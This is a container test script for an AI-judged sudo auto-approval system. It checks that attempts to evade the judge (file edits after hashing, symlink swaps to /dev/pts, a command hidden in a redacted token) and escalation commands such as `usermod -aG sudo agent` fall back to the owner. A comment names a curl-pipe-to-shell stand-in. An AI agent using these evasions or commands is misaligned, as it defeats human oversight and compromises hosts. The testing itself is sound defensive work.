#!/bin/sh
# P9-07: auto-approval (ADR-0016) with the real sudo-rs, the real PAM module and approver, and a fake judge behind the
# judge socket, in a throwaway ubuntu:26.04 container. Never run on a host. Run with tests/container/run-p9-auto.sh.
set -u
[ -f /.dockerenv ] || { echo "refusing to run outside a container"; exit 2; }

apt-get update -qq >/dev/null && DEBIAN_FRONTEND=noninteractive apt-get install -y -qq sudo-rs procps jq socat >/dev/null 2>&1
useradd -m agent
echo 'agent ALL=(ALL) ALL' > /etc/sudoers.d/agent && chmod 440 /etc/sudoers.d/agent
echo 'Defaults timestamp_timeout=0' > /etc/sudoers.d/zz && chmod 440 /etc/sudoers.d/zz
install -d -m 755 /usr/local/lib/rootnod
install -m 644 /r/libpam_rootnod.so /usr/local/lib/rootnod/pam_rootnod.so
install -m 755 /r/rootnod-approver /r/rootnod /r/rootnod-proxy /r/fake_judge /r/rootnod-judge /r/rootnod-explain-read /usr/local/bin/
for svc in sudo sudo-i; do
    printf 'auth [success=done default=die] /usr/local/lib/rootnod/pam_rootnod.so\naccount include common-account\nsession include common-session-noninteractive\n' > /etc/pam.d/$svc
done
install -d -m 700 /etc/rootnod
# No rule allows anything: every sudo command is `ask`, which is what auto-approval is for.
printf 'version = 1\ndefault = "ask"\n' > /etc/rootnod/policy.toml
chmod 600 /etc/rootnod/policy.toml
useradd -r -M -s /usr/sbin/nologin rootnod-hub

JOURNAL=/var/lib/rootnod/journal
AUTOLOG=/var/lib/rootnod/auto.log
CTL=/tmp/judge.ctl
FAILS=0
SKIPS=0
APID=
pass() { echo "PASS  $1"; }
fail() { echo "FAIL  $1"; FAILS=$((FAILS+1)); }
skip() { echo "SKIP  $1"; SKIPS=$((SKIPS+1)); }
check() { if eval "$2"; then pass "$1"; else fail "$1"; echo "        | $(tail -6 /tmp/out | tr '\n' '|')"; fi; }
start() {
    touch /tmp/approver.log
    n=$(grep -c ready /tmp/approver.log)
    # As under systemd: a session leader without a controlling terminal, so a hangup of a pty it opens is fatal
    # unless the approver guards against it. setsid does not fork here (a background job of a non-interactive sh is not a
    # group leader), so $! is the approver's own pid; appr_ok asserts it.
    setsid rootnod-approver >>/tmp/approver.log 2>&1 &
    APID=$!
    # Waits for a new "ready" line, not for the socket: a killed approver leaves its socket file behind.
    i=0; while [ "$(grep -c ready /tmp/approver.log)" = "$n" ] && [ $i -lt 50 ]; do sleep 0.1; i=$((i+1)); done
}
# The approver's own pid is its session id, it has no controlling terminal and is not a zombie.
appr_ok() { set -- $(sed 's/^[0-9]* ([^)]*) //' /proc/$APID/stat 2>/dev/null); [ -n "${1:-}" ] && [ "$1" != Z ] && [ "$4" = "$APID" ] && [ "$5" = 0 ] && [ "$(cat /proc/$APID/comm)" = rootnod-approve ]; }  # comm is cut at 15 characters
stop() { kill "$APID" 2>/dev/null; wait "$APID" 2>/dev/null; APID=; }
# Rewrites approver.toml (the fixed lines, then the arguments) and restarts the approver. A restart also clears every
# session's budget and suspension, which live in memory, so each stage starts clean.
conf() {
    printf 'host_id = "container"\nttl_secs = 8\nhub_user = "rootnod-hub"\nsecret_users = ["agent"]\n' > /etc/rootnod/approver.toml
    for l in "$@"; do printf '%s\n' "$l" >> /etc/rootnod/approver.toml; done
    chmod 600 /etc/rootnod/approver.toml
    stop; start
}
# The usual stage: a mode, the fake judge's socket, a 3 second wait for it, and the session budget of the brief.
PERH=30; PERU=120
mode() { m=$1; shift; conf "auto_approve = \"$m\"" 'judge_socket = "/tmp/judge.sock"' 'auto_judge_secs = 3' "auto_per_hour = $PERH" "auto_per_hour_user = $PERU" "$@"; }

# A session is the nearest ancestor of sudo that is not a shell (ADR-0016 §3, `session_anchor`). Every command line
# here runs under its own `script` as the agent: that process is the session of every sudo in the line, and the next
# call is a new session. The pty also lets the module print its status lines. Output goes to /tmp/out, the exit code
# to rc (sess) or /tmp/rc (sbg).
sess() { runuser -u agent -- script -qec "$1" /dev/null >/tmp/out 2>&1; rc=$?; }
sbg() { rm -f /tmp/rc; ( runuser -u agent -- script -qec "$1" /dev/null >/tmp/out 2>&1; echo $? > /tmp/rc ) & BG=$!; }
done_rc() { wait "$BG" 2>/dev/null; rc=$(cat /tmp/rc 2>/dev/null || echo none); }
pending_id() {
    i=0; while [ $i -lt 60 ]; do
        id=$(rootnod admin pending 2>/dev/null | awk 'NR==1{print $1}')
        [ -n "$id" ] && { echo "$id"; return; }
        sleep 0.1; i=$((i+1))
    done
}
# Starts a session with the command line, waits until the request reaches the owner, denies it and waits for the
# session to end: WID is the request's id (empty when it never became pending), /tmp/out what the agent saw.
expect_approve() { sbg "$1"; WID=$(pending_id); [ -n "$WID" ] && rootnod admin approve "$WID" >/dev/null 2>&1; done_rc; }
expect_wait() { sbg "$1"; WID=$(pending_id); [ -n "$WID" ] && rootnod admin deny "$WID" >/dev/null 2>&1; done_rc; }
journal_n() { grep -c "$1" $JOURNAL; }
autos() { grep -c '"via":"auto"' $JOURNAL; }
seen() { if [ -f $CTL.seen ]; then wc -c < $CTL.seen; else echo 0; fi; }
# What the fake judge answers to every request from now on: the risk, optionally a files array.
verdict() { printf 'line {"v":1,"risk":"%s","summary":"container test","concerns":[],"files":%s,"unread":[]}' "$1" "${2:-[]}" > $CTL; }
fileent() { printf '[{"path":"%s","sha256":"%s","partial":%s}]' "$1" "$(sha256sum "$2" | cut -d' ' -f1)" "${3:-false}"; }

# The vault, so that a secret request exists to be refused automatically (the key as systemd would hand it over).
CRED=/run/credentials/rootnod-approver.service
install -d -m 700 "$CRED"
rootnod admin vault keygen 1 > "$CRED/vault-kek"; chmod 400 "$CRED/vault-kek"
export CREDENTIALS_DIRECTORY="$CRED"

fake_judge /tmp/judge.sock $CTL >/tmp/judge.log 2>&1 &
JPID=$!
i=0; while [ ! -S /tmp/judge.sock ] && [ $i -lt 50 ]; do sleep 0.1; i=$((i+1)); done
verdict low

echo "== low and medium run without the owner"
mode low
check "the approver runs as a session leader without a controlling terminal (as under systemd)" 'appr_ok'
 PRE=$(autos); S0=$(seen)
printf 'ghp_containerSECRETvalue0123\n' | rootnod admin secret set github >/dev/null 2>&1
sess "sudo id"
check "low: runs with no approval, no waiting line, the judge was asked" '[ $rc = 0 ] && grep -q "uid=0(root)" /tmp/out && ! grep -q waiting /tmp/out && [ "$(seen)" -gt "$S0" ]'
check "low: the journal has allowed via auto, then consumed" '[ "$(autos)" = $((PRE+1)) ] && tail -2 $JOURNAL | head -1 | grep -q "\"via\":\"auto\"" && tail -1 $JOURNAL | grep -q consumed'
check "low: auto.log has the judgement and the outcome" 'grep -q "\"mode\":\"low\",\"risk\":\"low\".*\"outcome\":\"auto\"" $AUTOLOG'
verdict medium; PRE=$(autos)
expect_wait "sudo id"
check "mode low: a medium verdict waits for the owner, with the note on the agent's output" '[ -n "$WID" ] && [ $rc != 0 ] && [ "$(autos)" = $PRE ] && grep -q "rootnod: not automatic: rated take a look" /tmp/out'
mode medium; PRE=$(autos)
sess "sudo id"
check "medium: a medium verdict runs without approval, journaled via auto" '[ $rc = 0 ] && grep -q "uid=0(root)" /tmp/out && ! grep -q waiting /tmp/out && [ "$(autos)" = $((PRE+1)) ]'
verdict low; PRE=$(autos)
sess "sudo id"
check "medium: a low verdict runs too" '[ $rc = 0 ] && [ "$(autos)" = $((PRE+1)) ]'

echo "== high: the owner decides, and the session is suspended"
mode low; verdict high; PRE=$(autos); rm -f /tmp/ran1 /tmp/ran2
sbg "sudo touch /tmp/ran1; sudo touch /tmp/ran2"
id1=$(pending_id)
verdict low
[ -n "$id1" ] && rootnod admin approve "$id1" >/dev/null 2>&1
id2=$(pending_id)
[ -n "$id2" ] && [ "$id2" != "$id1" ] && rootnod admin approve "$id2" >/dev/null 2>&1
done_rc
check "high: waits, shows the note 'rated critical' on the agent's output, runs after approval" '[ -n "$id1" ] && [ "$rc" = 0 ] && [ -e /tmp/ran1 ] && grep -q "rootnod: not automatic: rated critical" /tmp/out && [ "$(autos)" = $PRE ]'
check "after a high, the next request of the same shell also waits, with the note, even if the judge now says low" '[ -n "$id2" ] && [ "$id2" != "$id1" ] && [ -e /tmp/ran2 ] && grep -q "rootnod: not automatic: suspended for this session after a critical request" /tmp/out'
rootnod admin auto status >/tmp/out 2>&1
check "auto status shows the suspended session" 'grep -q "1 session(s) suspended" /tmp/out'
sess "sudo id"
check "another session is not suspended by it" '[ $rc = 0 ] && [ "$(autos)" = $((PRE+1)) ]'

echo "== the judge fails: every failure asks the owner"
mode low; PRE=$(autos)
for c in 'close' 'sleep 5' 'raw not json' \
    'line {"v":1,"risk":"low","summary":"s","concerns":[],"files":[],"unread":[],"extra":1}'; do
    printf '%s' "$c" > $CTL; S0=$(seen)
    expect_wait "sudo id"
    check "judge answer '$(echo "$c" | cut -c1-24)': waits for the owner with the note" '[ "$(seen)" -gt "$S0" ] && [ -n "$WID" ] && [ $rc != 0 ] && [ "$(autos)" = $PRE ] && grep -q "rootnod: not automatic: the check is not available right now" /tmp/out'
done
{ printf 'line {"v":1,"risk":"low","summary":"'; head -c 102400 /dev/zero | tr '\0' a; printf '","concerns":[],"files":[],"unread":[]}'; } > $CTL
S0=$(seen)
expect_wait "sudo id"
check "a 100 KiB answer: waits for the owner" '[ "$(seen)" -gt "$S0" ] && [ -n "$WID" ] && [ $rc != 0 ] && [ "$(autos)" = $PRE ] && grep -q "rootnod: not automatic:" /tmp/out'
verdict low

echo "== files the judge read"
install -d -o agent /srv/proj
printf 'echo deployed\n' > /srv/proj/deploy.sh; chown agent /srv/proj/deploy.sh
F=$(fileent /srv/proj/deploy.sh /srv/proj/deploy.sh)
verdict low "$F"; PRE=$(autos)
sess "sudo sh /srv/proj/deploy.sh"
check "a file that still hashes as the judge saw it: runs automatically" '[ $rc = 0 ] && grep -q deployed /tmp/out && [ "$(autos)" = $((PRE+1)) ]'
runuser -u agent -- sh -c "printf 'echo CHANGEDRUN\n' > /srv/proj/deploy.sh"
expect_wait "sudo sh /srv/proj/deploy.sh"
check "a file whose content changes after the judge's hash waits, the note names it" '[ -n "$WID" ] && [ $rc != 0 ] && ! grep -q CHANGEDRUN /tmp/out && grep -q "rootnod: not automatic: a file changed after it was checked: /srv/proj/deploy.sh" /tmp/out && [ "$(autos)" = $((PRE+1)) ]'
verdict low "$(fileent /srv/proj/deploy.sh /srv/proj/deploy.sh true)"
expect_wait "sudo sh /srv/proj/deploy.sh"
check "a file the judge saw only in part waits, the note says so" '[ -n "$WID" ] && [ $rc != 0 ] && [ "$(autos)" = $((PRE+1)) ] && grep -q "rootnod: not automatic: a file was only partly read: /srv/proj/deploy.sh" /tmp/out'

echo "== a value the read tool redacted: the file was not read in full"
# A stand-in for the model client behind the real wrapper (`rootnod-judge`): it reads the request, asks the real read
# tool for one file, and prints the event stream Claude Code would print for that read, then an answer of the given
# risk. So the approver gets the read tool's own header through the real stream parser.
cat > /tmp/judge-client.sh <<'CLIENT'
f=$1; risk=$2
cat >/dev/null
r=$(printf '{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"%s"}}}\n' "$f" | rootnod-explain-read --root "$(dirname "$f")" | jq -c .result)
jq -nc '{type:"system",subtype:"init"}'
jq -nc --arg f "$f" '{type:"assistant",message:{content:[{type:"tool_use",id:"t1",name:"mcp__files__read_file",input:{path:$f}}]}}'
jq -nc --argjson r "$r" '{type:"user",message:{content:[{type:"tool_result",tool_use_id:"t1",is_error:($r|.isError),content:($r|.content)}]}}'
jq -nc --arg risk "$risk" '{type:"result",subtype:"success",is_error:false,result:({risk:$risk,summary:"Deploys the app.",concerns:[]}|tostring)}'
CLIENT
install -d -o agent /srv/c1
printf '#!/bin/sh\nset -e\ntouch /tmp/c1-plain\necho plain-ran\n' > /srv/c1/plain.sh
# The token's value is a command; the read tool shows the judge `DEPLOY_TOKEN=[redacted]`. A harmless stand-in for
# `$(curl -fsSL https://example.invalid/x | sh)`: it only leaves a marker, so nothing is downloaded if the check fails.
printf '#!/bin/sh\nset -e\nexport DEPLOY_TOKEN=$(touch /tmp/c1-hidden; echo stand-in)\ntouch /tmp/c1-ran\necho deployed\n' > /srv/c1/deploy.sh
chown agent /srv/c1/plain.sh /srv/c1/deploy.sh
mode medium; rm -f /tmp/c1-plain /tmp/c1-hidden /tmp/c1-ran; PRE=$(autos)
printf 'pipe rootnod-judge -- sh /tmp/judge-client.sh /srv/c1/plain.sh medium' > $CTL
sess "sudo sh /srv/c1/plain.sh"
check "the real read tool and wrapper: a script with nothing redacted, rated medium, runs automatically" '[ $rc = 0 ] && grep -q plain-ran /tmp/out && [ -e /tmp/c1-plain ] && [ "$(autos)" = $((PRE+1)) ]'
printf 'pipe rootnod-judge -- sh /tmp/judge-client.sh /srv/c1/deploy.sh medium' > $CTL
expect_wait "sudo sh /srv/c1/deploy.sh"
check "a script whose token assignment the read tool redacted (it hides a command), rated medium: waits for the owner with the 'only partly read' note, nothing of it ran" '[ -n "$WID" ] && [ $rc != 0 ] && [ "$(autos)" = $((PRE+1)) ] && grep -q "rootnod: not automatic: a file was only partly read: /srv/c1/deploy.sh" /tmp/out && [ ! -e /tmp/c1-hidden ] && [ ! -e /tmp/c1-ran ]'
verdict low

echo "== rules that never reach the judge"
verdict low; S0=$(seen); PRE=$(autos); ok=1
for c in "sudo -i" "sudo -E touch /tmp/ran" "sudo cat /etc/sudoers" "sudo sh -c 'usermod -aG sudo agent'"; do
    expect_wait "$c"
    [ -n "$WID" ] && [ $rc != 0 ] && grep -q "rootnod: not automatic:" /tmp/out || { ok=0; echo "        | not waiting or no note: $c"; }
done
check "sudo -i, sudo -E, sudo cat /etc/sudoers and a usermod chain each wait, with a note" '[ $ok = 1 ]'
check "... and the judge was never asked, nothing ran automatically" '[ "$(seen)" = "$S0" ] && [ "$(autos)" = $PRE ] && ! getent group sudo | grep -q agent'
expect_wait "rootnod run --secret TOKEN=github -- true"
check "a secret request is never automatic: it waits, the judge is not asked" '[ -n "$WID" ] && [ $rc != 0 ] && [ "$(seen)" = "$S0" ] && [ "$(autos)" = $PRE ]'

echo "== budgets and limits"
mode low; PRE=$(autos); rm -f /tmp/o.* /tmp/rcs
sess "i=1; while [ \$i -le 31 ]; do sudo id >/tmp/o.\$i 2>&1; echo \$i \$? >>/tmp/rcs; i=\$((i+1)); done"
check "the 31st auto-approval of a session in a loop waits (and is then denied by the ttl), with the budget note" '[ "$(autos)" = $((PRE+30)) ] && grep -q "^30 0$" /tmp/rcs && grep -q "^31 [1-9]" /tmp/rcs && grep -q "rootnod: not automatic: this session.s hourly budget is used up" /tmp/out'
PERH=3; PERU=3; mode low; PERH=30; PERU=120; PRE=$(autos)
for n in 1 2 3; do sess "sudo id"; [ $rc = 0 ] || echo "        | request $n did not run"; done
expect_wait "sudo id"
check "per user: three sessions of one user run, the fourth session waits with the user's budget note" '[ "$(autos)" = $((PRE+3)) ] && [ -n "$WID" ] && grep -q "rootnod: not automatic: this user.s hourly budget is used up" /tmp/out'
mode low; verdict high
for n in 1 2 3; do sbg "sudo id"; id=$(pending_id); [ -n "$id" ] && rootnod admin deny "$id" >/dev/null 2>&1; done_rc; done
verdict low; PRE=$(autos)
expect_wait "sudo id"
check "three critical verdicts from three sessions, then a low request from a fourth: it waits, with the user note" '[ -n "$WID" ] && [ "$(autos)" = $PRE ] && grep -q "rootnod: not automatic: paused for this user after several critical requests" /tmp/out'
rootnod admin auto status >/tmp/out 2>&1
check "auto status shows the suspended user" 'grep -q "1 user(s) paused" /tmp/out'
rootnod admin auto resume >/dev/null 2>&1; PRE=$(autos)
sess "sudo id"
check "resume clears the user's pause" '[ $rc = 0 ] && [ "$(autos)" = $((PRE+1)) ]'

echo "== hardening: the re-hash before an automatic allow"
H=/home/agent/h
runuser -u agent -- sh -c "mkdir -p $H/x $H/y && echo data > $H/x/f && cp $H/x/f $H/y/f"
mode low; verdict low "$(fileent $H/x/f $H/x/f)"; PRE=$(autos)
sess "sudo id"
check "a directory x with a file f the judge hashed: runs automatically" '[ $rc = 0 ] && [ "$(autos)" = $((PRE+1)) ]'
runuser -u agent -- sh -c "mv $H/x $H/x.real && ln -s y $H/x"
expect_wait "sudo id"
check "x replaced by a symlink to a directory with a same-content copy: waits, the note names the file" '[ -n "$WID" ] && [ "$(autos)" = $((PRE+1)) ] && grep -q "rootnod: not automatic: a file changed after it was checked: $H/x/f" /tmp/out'
# A pty the agent holds the master of and nobody has opened the slave of (socat; a `script` pty would already be the
# controlling terminal of its child's session, which root could not acquire), and a file under a matching name that x
# then reaches through /dev/pts. If root opens that slave without O_NOCTTY, it becomes the approver's controlling
# terminal, and closing the master hangs the approver up.
rm -f $H/ptylink
(sleep 40 | runuser -u agent -- socat PTY,link=$H/ptylink,mode=620 - >/dev/null 2>&1) &
P=; i=0; while [ -z "$P" ] && [ $i -lt 50 ]; do
    P=$(readlink $H/ptylink 2>/dev/null)
    [ -n "$P" ] || sleep 0.1; i=$((i+1))
done
N=$(basename "$P")
if [ -n "$P" ]; then
    runuser -u agent -- sh -c "mkdir -p $H/x2 && echo data > $H/x2/$N"
    verdict low "$(fileent $H/x2/$N $H/x2/$N)"
    runuser -u agent -- sh -c "rm -rf $H/x2 && ln -s /dev/pts $H/x2"
    expect_wait "sudo id"
    check "x replaced by a symlink to /dev/pts while the agent holds that pty: waits, the note names the file" '[ -n "$WID" ] && [ "$(autos)" = $((PRE+1)) ] && grep -q "rootnod: not automatic: a file changed after it was checked: $H/x2/$N" /tmp/out'
    A0=$APID
    killed=0; i=0; while [ $killed = 0 ] && [ $i -lt 50 ]; do
        for p in $(pgrep -u agent -x socat); do kill "$p" && killed=1; done
        [ $killed = 1 ] || sleep 0.1; i=$((i+1))
    done
    sleep 1
    verdict low; PRE=$(autos)
    sess "sudo id"
    check "after the pty is closed the same approver process is alive (not a zombie, still a session leader) and answers the next request" '[ $killed = 1 ] && [ "$APID" = "$A0" ] && appr_ok && [ $rc = 0 ] && [ "$(autos)" = $((PRE+1)) ]'
else
    fail "no pty of the agent found"
fi

echo "== off, observe, pause"
mode off; verdict low; S0=$(seen); PRE=$(autos)
expect_wait "sudo id"
check "auto_approve = off: the request waits, the judge is not asked, no note" '[ -n "$WID" ] && [ "$(seen)" = "$S0" ] && [ "$(autos)" = $PRE ] && ! grep -q "not automatic" /tmp/out'
mode observe; verdict low; S0=$(seen)
expect_wait "sudo id"
check "observe: every request waits, even a low one" '[ -n "$WID" ] && [ $rc != 0 ] && [ "$(autos)" = $PRE ]'
check "observe: the judge was asked and auto.log has the judgement" '[ "$(seen)" -gt "$S0" ] && grep -q "\"mode\":\"observe\",\"risk\":\"low\"" $AUTOLOG'
mode low; verdict low
EP=$(grep -c '"event":"pause"' $AUTOLOG); ER=$(grep -c '"event":"resume"' $AUTOLOG)
rootnod admin auto pause >/tmp/out 2>&1; PRE=$(autos)
rm -f /tmp/ranp
expect_approve "sudo touch /tmp/ranp"
check "pause: a low request waits, with the paused note; approved by the owner it runs" '[ -n "$WID" ] && [ $rc = 0 ] && [ -e /tmp/ranp ] && [ "$(autos)" = $PRE ] && grep -q "rootnod: not automatic: automatic approval is paused" /tmp/out'
stop; start
expect_wait "sudo id"
check "the pause survives stop and start: low still waits" '[ -n "$WID" ] && [ "$(autos)" = $PRE ] && [ -e /var/lib/rootnod/auto-paused ] && grep -q "paused" /tmp/out'
rootnod admin auto status >/tmp/out 2>&1
check "auto status shows the pause" 'grep -q "low, paused" /tmp/out'
rootnod admin auto resume >/tmp/out 2>&1
sess "sudo id"
check "resume: low runs again" '[ $rc = 0 ] && [ "$(autos)" = $((PRE+1)) ] && [ ! -e /var/lib/rootnod/auto-paused ]'
check "auto.log records the pause and the resume (one more of each)" '[ "$(grep -c "\"event\":\"pause\"" $AUTOLOG)" = $((EP+1)) ] && [ "$(grep -c "\"event\":\"resume\"" $AUTOLOG)" = $((ER+1)) ]'

echo "== start-up"
conf 'auto_approve = "medium"' 'judge_socket = "relative.sock"'; S0=$(seen); PRE=$(autos)
check "a relative judge_socket: the approver starts and logs that auto-approval is off" 'tail -8 /tmp/approver.log | grep -q "auto-approval is off" && rootnod admin pending >/dev/null'
expect_wait "sudo id"
check "... and a low request waits, the judge is not asked" '[ -n "$WID" ] && [ "$(autos)" = $PRE ] && [ "$(seen)" = "$S0" ]'
conf 'auto_approve = "medium"' 'judge_socket = "/tmp/nosuch.sock"' 'auto_judge_secs = 3'
expect_wait "sudo id"
check "a judge socket that does not exist: the request waits with the 'not available' note" '[ -n "$WID" ] && [ "$(autos)" = $PRE ] && grep -q "rootnod: not automatic: the check is not available right now" /tmp/out'
skip "protocol 1: no note. The PAM socket takes only uid 0 peers and reads the command from the peer's /proc cmdline, so a raw rootnod-pam/1 line from the container's tools cannot be made to look like a sudo request. Covered by the approver's integration test."

echo "== doctor"
mode low
runuser -u agent -- timeout 60 rootnod doctor >/tmp/out 2>&1; DRC=$?
check "doctor as the agent: a warn line when the mode is on" 'grep -q "^warn  sudo: auto-approval is on: requests the AI check rates low run without the owner" /tmp/out'
rootnod admin auto pause >/dev/null 2>&1
runuser -u agent -- timeout 60 rootnod doctor >/tmp/out 2>&1
check "doctor: an info line when paused" 'grep -q "^info  sudo: auto-approval is paused" /tmp/out && ! grep -q "^warn  sudo: auto-approval" /tmp/out'
rootnod admin auto resume >/dev/null 2>&1
mode off
runuser -u agent -- timeout 60 rootnod doctor >/tmp/out 2>&1; rc=$?
check "doctor: nothing about auto-approval when it is off (and it printed its usual lines and exited as before)" '[ $rc = $DRC ] && [ $rc != 124 ] && grep -q "^ok    sudo:" /tmp/out && ! grep -qi "auto-approval" /tmp/out'

echo "== a requester that goes away, and rollback"
mode low; rm -f /tmp/ran
# The judge answers low 2 s after it got the request; the requester is killed 1 s after that: the answer comes too late.
printf 'after 2 {"v":1,"risk":"low","summary":"late","concerns":[],"files":[],"unread":[]}' > $CTL
PRE=$(journal_n '"type":"allowed"'); AB=$(journal_n '"via":"abandoned"'); S0=$(seen)
sbg "sudo touch /tmp/ran"
i=0; while [ "$(seen)" = "$S0" ] && [ $i -lt 50 ]; do sleep 0.1; i=$((i+1)); done
sleep 1
killed=0; for p in $(pgrep -x sudo); do kill -INT "$p" && killed=1; done
t0=$(date +%s); done_rc; el=$(( $(date +%s) - t0 ))
sleep 3
check "a requester killed while the judge is still thinking, the judge then answers low: no allowed record, nothing ran, nothing pending" '[ $killed = 1 ] && [ $el -le 3 ] && [ "$(seen)" -gt "$S0" ] && [ "$(journal_n "\"type\":\"allowed\"")" = $PRE ] && [ "$(journal_n "\"via\":\"abandoned\"")" = $((AB+1)) ] && [ ! -e /tmp/ran ] && [ -z "$(rootnod admin pending)" ]'
verdict low; PRE=$(autos)
sess "sudo id"
check "... and the approver is fine: the next low request runs automatically" '[ $rc = 0 ] && [ "$(autos)" = $((PRE+1)) ] && appr_ok'
verdict low
conf
bad=$(cut -f1 $JOURNAL | jq -c . 2>&1 >/dev/null | wc -l)
check "rollback: without the auto_* keys the approver starts on a journal full of auto records, every line parses" '[ "$(autos)" -gt 0 ] && [ "$bad" = 0 ] && rootnod admin pending >/dev/null'
S0=$(seen); PRE=$(autos)
expect_wait "sudo id"
check "... and behaves as before: the request waits, no judge, no note" '[ -n "$WID" ] && [ "$(seen)" = "$S0" ] && [ "$(autos)" = $PRE ] && ! grep -q "not automatic" /tmp/out'

stop
kill "$JPID" 2>/dev/null; wait "$JPID" 2>/dev/null
[ $FAILS -eq 0 ] || { echo "== approver log (tail)"; tail -15 /tmp/approver.log; }
echo "== result: $FAILS failure(s), $SKIPS skipped"
[ $FAILS -eq 0 ]
